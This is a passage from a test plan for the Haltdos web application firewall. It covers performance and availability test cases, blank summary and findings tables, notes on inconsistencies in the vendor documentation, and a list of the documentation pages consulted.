**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Same load with RECORD, then MITIGATION.
2. Mix 90% legitimate / 10% attack requests.
3. Compare latency and CPU.

**Expected Result:**
Overhead is acceptable for the SLA; MITIGATION is not meaningfully slower than RECORD.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-189: Overhead of Paranoia level, LibInjection and signature validation

**Test Case ID:** WAF-189

**Feature:** Overhead of Paranoia level, LibInjection and signature validation

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Measure the impact of stronger inspection.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Baseline LOW; then MEDIUM, HIGH, UNDER ATTACK; then enable LibInjection and Signature Validation.
2. Record p95 and CPU for each.

**Expected Result:**
Overhead increases predictably; choose the level that fits capacity.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-190: Rule-count and regex complexity impact

**Test Case ID:** WAF-190

**Feature:** Rule-count and regex complexity impact

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/

**Objective:** Measure latency with many custom rules.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Script to create 50 and 200 Firewall rules (via API or UI).

**Test Procedure:**

1. Baseline.
2. With 50 rules, 200 rules.
3. Add a deliberately heavy regex on a URI and send long inputs (observe only).
4. Record config deploy time.

**Expected Result:**
Latency grows gradually; no single rule causes spikes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-191: Large request/response and upload performance

**Test Case ID:** WAF-191

**Feature:** Large request/response and upload performance

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/anti_virus

**Objective:** Measure upload/download throughput with AV on/off.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Files 1, 10, 100 MB (within Max Body Size).

**Test Procedure:**

1. Upload each file with AV DISABLED, INTERNAL, EXTERNAL.
2. Download a large file with and without compression.
3. Compare time and WAF resource use.

**Expected Result:**
Throughput stays within targets; AV latency recorded.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-192: TLS handshake and keep-alive performance

**Test Case ID:** WAF-192

**Feature:** TLS handshake and keep-alive performance

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Measure new-connection cost and reuse.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. `ab -n 2000 -c 20 https://<WAF>/` (no keep-alive) vs `ab -k`.
2. Compare TLS 1.2 vs 1.3 and cipher profiles.

**Expected Result:**
Keep-alive and TLS 1.3 improve latency; record numbers.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-193: Caching and compression benefit

**Test Case ID:** WAF-193

**Feature:** Caching and compression benefit

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/loadBalancing/caching/

**Objective:** Measure improvements.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Run static-content load with caching/compression off then on.
2. Compare origin RPS, bandwidth and latency.

**Expected Result:**
Origin load and bandwidth drop with caching/compression.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-194: Concurrency ramp to an agreed ceiling

**Test Case ID:** WAF-194

**Feature:** Concurrency ramp to an agreed ceiling

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf

**Objective:** Find behaviour at increasing load without causing an outage.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Stop conditions: error rate > 1%, p95 > 2x baseline, or CPU > 80%.

**Test Procedure:**

1. Ramp 10 -> 50 -> 100 -> 200 users in 5-minute steps.
2. Stop at the first stop condition.
3. Record the highest stable level.

**Expected Result:**
Capacity noted for sizing against the Haltdos hardware/VM spec.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-195: Configuration deployment under traffic

**Test Case ID:** WAF-195

**Feature:** Configuration deployment under traffic

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/

**Objective:** Verify that deploying rule changes does not drop live traffic.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Run steady load (50 RPS).
2. Add and deploy a rule; repeat three times.
3. Count failed requests/resets during each deploy.

**Expected Result:**
No (or negligible) failures during deploy.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-196: Availability: origin failure and recovery

**Test Case ID:** WAF-196

**Feature:** Availability: origin failure and recovery

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/servergroup/

**Objective:** Measure impact of origin loss on clients.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Run steady load; stop one origin; measure errors and time to recover.
2. Restore and measure return.

**Expected Result:**
Failed requests limited to the detection window; no stuck sessions.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-197: Learning mode resource overhead

**Test Case ID:** WAF-197

**Feature:** Learning mode resource overhead

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/learning

**Objective:** Measure the impact of ML learning and mitigation.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Run baseline.
2. Enable LEARNING ONLY; rerun.
3. Enable LEARN & MITIGATE; rerun.
4. Record CPU/RAM and latency.

**Expected Result:**
Overhead documented; acceptable for production.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

# 13. Overall Test Summary

Complete after testing. The Total column is the number of test cases in this plan; all other columns are for the assessor.

| **Section**                                | **Total** | **Not Tested** | **Pass** | **Fail** | **Partial** | **N/A** | **Done %** |
|--------------------------------------------|-----------|----------------|----------|----------|-------------|---------|------------|
| 9.1 Core WAF Protection                    | 27        |                |          |          |             |         |            |
| 9.2 Rules and Custom Policies              | 23        |                |          |          |             |         |            |
| 9.3 Script Security / Traffic Manipulation | 19        |                |          |          |             |         |            |
| 9.4 Bot Protection                         | 13        |                |          |          |             |         |            |
| 9.5 DDoS and Traffic                       | 14        |                |          |          |             |         |            |
| 9.6 API / Web Services                     | 12        |                |          |          |             |         |            |
| 9.7 File Upload / Antivirus                | 9         |                |          |          |             |         |            |
| 9.8 SSL/TLS                                | 12        |                |          |          |             |         |            |
| 9.9 Advanced Protection                    | 6         |                |          |          |             |         |            |
| 9.10 Load Balancing (separate)             | 9         |                |          |          |             |         |            |
| 9.11 Monitoring / Integration              | 10        |                |          |          |             |         |            |
| 10.1 Evasion                               | 17        |                |          |          |             |         |            |
| 10.2 False Positives                       | 7         |                |          |          |             |         |            |
| 11 Logging Assessment                      | 8         |                |          |          |             |         |            |
| 12 Performance / Availability              | 11        |                |          |          |             |         |            |
| TOTAL                                      | 197       |                |          |          |             |         |            |

### Overall assessment (assessor to complete)

| **Item**                              | **Entry** |
|---------------------------------------|-----------|
| Overall conclusion                    |           |
| Editions / modules found not licensed |           |
| Attack classes with confirmed bypass  |           |
| Logging / integration gaps            |           |
| Performance headroom                  |           |
| Retest required                       |           |

| **Sign-off**    |     |
|-----------------|-----|
| Assessor / date |     |
| Reviewer / date |     |

# 14. Findings and Recommendations

### 14.1 Findings register (assessor to complete)

| **Finding** | **Test ID** | **Severity** | **Description / evidence** | **Recommendation** | **Owner / status** |
|-------------|-------------|--------------|----------------------------|--------------------|--------------------|
| F-01        |             |              |                            |                    |                    |
| F-02        |             |              |                            |                    |                    |
| F-03        |             |              |                            |                    |                    |
| F-04        |             |              |                            |                    |                    |
| F-05        |             |              |                            |                    |                    |
| F-06        |             |              |                            |                    |                    |
| F-07        |             |              |                            |                    |                    |
| F-08        |             |              |                            |                    |                    |
| F-09        |             |              |                            |                    |                    |
| F-10        |             |              |                            |                    |                    |
| F-11        |             |              |                            |                    |                    |
| F-12        |             |              |                            |                    |                    |
| F-13        |             |              |                            |                    |                    |
| F-14        |             |              |                            |                    |                    |

### 14.2 Pre-test documentation observations to confirm

These are inconsistencies seen in the official documentation, not test results. Confirm each in your installed version.

| **Topic**                       | **Observation in documentation**                                                                               | **Action**                                                               |
|---------------------------------|----------------------------------------------------------------------------------------------------------------|--------------------------------------------------------------------------|
| Operational Mode default        | Settings page: default RECORD (logs, does not block)                                                           | Confirm default in your build; move to MITIGATION before security tests. |
| Paranoia Level default          | Settings page shows default 'RECORD', which is not a valid paranoia value                                      | Record the real default in the UI.                                       |
| Bot request rate/burst defaults | v7 page: 20 / 30; page labelled v8: 30 / 50                                                                    | Record installed defaults.                                               |
| ICAP port                       | Page default 1334; text says 1344 is the ICAP default                                                          | Use the port your ICAP server listens on.                                |
| JSON Policy limits              | Min/max table and description text give different ranges                                                       | Test boundaries empirically.                                             |
| Rate-limit 'Increment On'       | Description lists IP, UA, URI etc.; accepted values list Request, Request-Size, Response-Size, Total Bandwidth | Use the UI options.                                                      |
| Response rule actions           | Action codes (REPLACE, REPLACE_ALL, EMBED_FINGERPRINT...) and description labels differ                        | Use the UI; parameters of REPLACE are NOT STATED.                        |
| Rule staging defaults           | Text and code block give different defaults (10000/1000 requests, 7/4 days)                                    | Record actual defaults.                                                  |
| SIEM on Community               | Product page lists SIEM; comparison table says No                                                              | Test and record.                                                         |
| Professional upstream TLS       | Comparison table says Yes; Professional SSL page shows no such setting                                         | Verify in the Professional UI.                                           |
| Listener service type           | Value list HTTP/STREAM/MAIL; overview text says HTTP, TCP, UDP                                                 | Use UI values.                                                           |
| Doc version drift               | Some unversioned 'enterprise' URLs returned v8 content; several settings pages could only be read on v6/v7     | Verify UI labels in your installed version.                              |

### 14.3 Items that could not be verified in official documentation

| **Item**                                                 | **Status**                                                                                 |
|----------------------------------------------------------|--------------------------------------------------------------------------------------------|
| XXE protection                                           | XML Policy and signature pages do not mention it (Section 9.1)                             |
| DOM-based XSS                                            | Client-side; not documented as a WAF capability                                            |
| Stored XSS response inspection                           | Only request-side signature behaviour is documented                                        |
| Malicious JavaScript detection                           | No dedicated feature documented                                                            |
| Script Rules Lua API                                     | Functions, variables and examples NOT STATED (only: Lua, return 1, request/response phase) |
| Behavior Rules engine                                    | Scoring/thresholds NOT STATED                                                              |
| Forwarder and Capture rules (listener rules)             | Listed in the v9 index; pages not read                                                     |
| Client-side TLS version control                          | Only upstream SSL protocols documented                                                     |
| Invalid / expired certificate behaviour                  | Not documented                                                                             |
| SIEM / SOAR configuration pages; syslog field-level page | Not found; syslog set-up only in KB 1016 / 3010                                            |
| Dedicated audit log page                                 | Not found; an audit rules API endpoint exists                                              |
| Enterprise licensing / add-on terms                      | Product page unreadable                                                                    |
| Some KB articles                                         | Only sampled; many are titles-only (flagged in test cases)                                 |

### 14.4 General recommendations for the assessment

- Test in MITIGATION, but start in RECORD in production-like environments to tune false positives, then switch (Haltdos guidance: Cases 9001/9007).

- Restrict the origin so it accepts traffic only from the WAF (KB 1068); otherwise the WAF can be bypassed.

- Keep Whitelist Rules narrow (URI + method + rule ID) and re-test attacks after every tuning step.

- Re-run this plan after signature updates, upgrades and configuration changes.

# 15. Official Documentation Sources

Pages were read in November 2026. Version labels in the page itself sometimes differed from the version in the URL; the test cases cite the URL used.

| **Source**                                                              | **URL**                                                                     |
|-------------------------------------------------------------------------|-----------------------------------------------------------------------------|
| Documentation home                                                      | https://docs.haltdos.com/                                                   |
| Knowledge Base: WAF / WAAP (v9)                                         | https://docs.haltdos.com/kb/waf/                                            |
| Knowledge Base: WAF / WAAP (v8)                                         | https://docs.haltdos.com/v8/kb/waf/                                         |
| Knowledge Base: Platform                                                | https://docs.haltdos.com/kb/platform/                                       |
| Feature Comparison (Community / Professional / Enterprise)              | https://docs.haltdos.com/professional/comparison/                           |
| Community introduction / features                                       | https://docs.haltdos.com/community/features                                 |
| Professional introduction / features                                    | https://docs.haltdos.com/professional/features/                             |
| WAF overview (v9)                                                       | https://docs.haltdos.com/enterprise/waf                                     |
| Machine Learning                                                        | https://docs.haltdos.com/enterprise/waf/machine-learning                    |
| Listener, operational settings, SSL management                          | https://docs.haltdos.com/enterprise/waf/listener/                           |
| Profile Settings                                                        | https://docs.haltdos.com/enterprise/waf/listener/profiles/settings          |
| Geo Filtering                                                           | https://docs.haltdos.com/enterprise/waf/listener/profiles/geo_filtering     |
| Antivirus                                                               | https://docs.haltdos.com/enterprise/waf/listener/profiles/anti_virus        |
| Bot Protection (v9 path; v7 content verified)                           | https://docs.haltdos.com/enterprise/waf/listener/profiles/bot               |
| Policy: Web / JSON / XML                                                | https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy |
| Signatures                                                              | https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures        |
| Rules index and all rule types                                          | https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/            |
| Rule conditions                                                         | https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/conditions  |
| Listener rules (Header, Redirect, Transform, Variable, Error, Upstream) | https://docs.haltdos.com/enterprise/waf/listener/rules/                     |
| Rule staging, Learning, Discovery, Advance Settings (v7)                | https://docs.haltdos.com/v7/enterprise/waf/listener/advance-settings/       |
| Server groups (v7), load balancing and monitors (v6)                    | https://docs.haltdos.com/v7/enterprise/waf/listener/servergroup/            |
| Caching                                                                 | https://docs.haltdos.com/enterprise/waf/listener/loadBalancing/caching/     |
| Incidents                                                               | https://docs.haltdos.com/enterprise/waf/incidents                           |
| Settings: Blacklist / Whitelist                                         | https://docs.haltdos.com/enterprise/waf/Settings/blacklist                  |
| User Groups                                                             | https://docs.haltdos.com/enterprise/waf/usergroups                          |
| Platform: integrations, API integration, cluster deployment             | https://docs.haltdos.com/enterprise/platform/                               |
| Haltdos API reference                                                   | https://docs.haltdos.com/api                                                |
| DDoS (separate product docs)                                            | https://docs.haltdos.com/enterprise/ddos/                                   |
| Troubleshooting cases 9001 to 9007                                      | https://docs.haltdos.com/troubleshooting                                    |
| Haltdos Community WAF product page                                      | https://www.haltdos.com/appsec/community-waf/                               |
| Haltdos Enterprise WAF product page (could not be read)                 | https://www.haltdos.com/appsec/enterprise-web-application-firewall/         |
| Haltdos Professional WAF marketplace listing                            | https://www.vultr.com/marketplace/apps/haltdos-professional-waf/            |

### Knowledge Base articles referenced

URL pattern: https://docs.haltdos.com/kb/waf/kb-NNNN. Referenced: 1001, 1002, 1003, 1004, 1005, 1008, 1010, 1011, 1012, 1013, 1014, 1016, 1017, 1020, 1021, 1022, 1026, 1027, 1028, 1033, 1034, 1035, 1038, 1040, 1041, 1042, 1046, 1047, 1048, 1050, 1051, 1052, 1055, 1057, 1058, 1059, 1060, 1061, 1063, 1065, 1067, 1068, 1071, 1075, 1076, 1077, 1080. Articles whose content was read: 1002, 1003, 1004, 1008, 1010, 1011, 1012, 1013, 1014, 1016, 1018, 1022, 1038, 1042, 1050, 1052, 1055, 1057, 1059, 1060, 1065, 1067, 1068, 1080. The others were taken from the article list (title only); their test cases rely on feature documentation and flag the gap.

Platform KB: 3001 NTP, 3002 config sync, 3005 scheduled reports, 3006 member access, 3007 malware alarms, 3010 syslog (https://docs.haltdos.com/kb/platform/).

Troubleshooting: https://docs.haltdos.com/troubleshooting/case-9001 to case-9007.
